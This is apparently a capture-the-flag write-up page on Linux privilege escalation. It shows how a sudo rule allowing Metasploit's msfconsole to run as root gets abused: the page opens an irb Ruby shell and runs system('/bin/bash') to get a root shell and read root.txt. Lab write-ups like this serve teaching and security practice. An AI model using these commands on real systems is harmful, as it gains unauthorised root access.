---
icon: terminal
---

# Sudo (Metasploit) - Linux Privilege Escalation

We check the `sudo` permissions:

```bash
sudo -l
```

<figure><img src="../../.gitbook/assets/{03C8AACD-67A2-4F59-8D25-34A880EE9ED6}.png" alt=""><figcaption></figcaption></figure>

We discover that we can run `Metasploit` as `root`:

```bash
sudo /opt/metasploit-framework-6.0.9/msfconsole
```

<figure><img src="../../.gitbook/assets/{3FC227BC-F9F4-45A6-A979-913A8C6AB152}.png" alt=""><figcaption></figcaption></figure>

In `msfconsole`, we open an interactive Ruby shell:

```ruby
irb
```

Then we run a Bash shell:

```ruby
system("/bin/bash")
```

We are now `root` and can read the flag `root.txt`! 

<figure><img src="../../.gitbook/assets/image (2907).png" alt=""><figcaption></figcaption></figure>
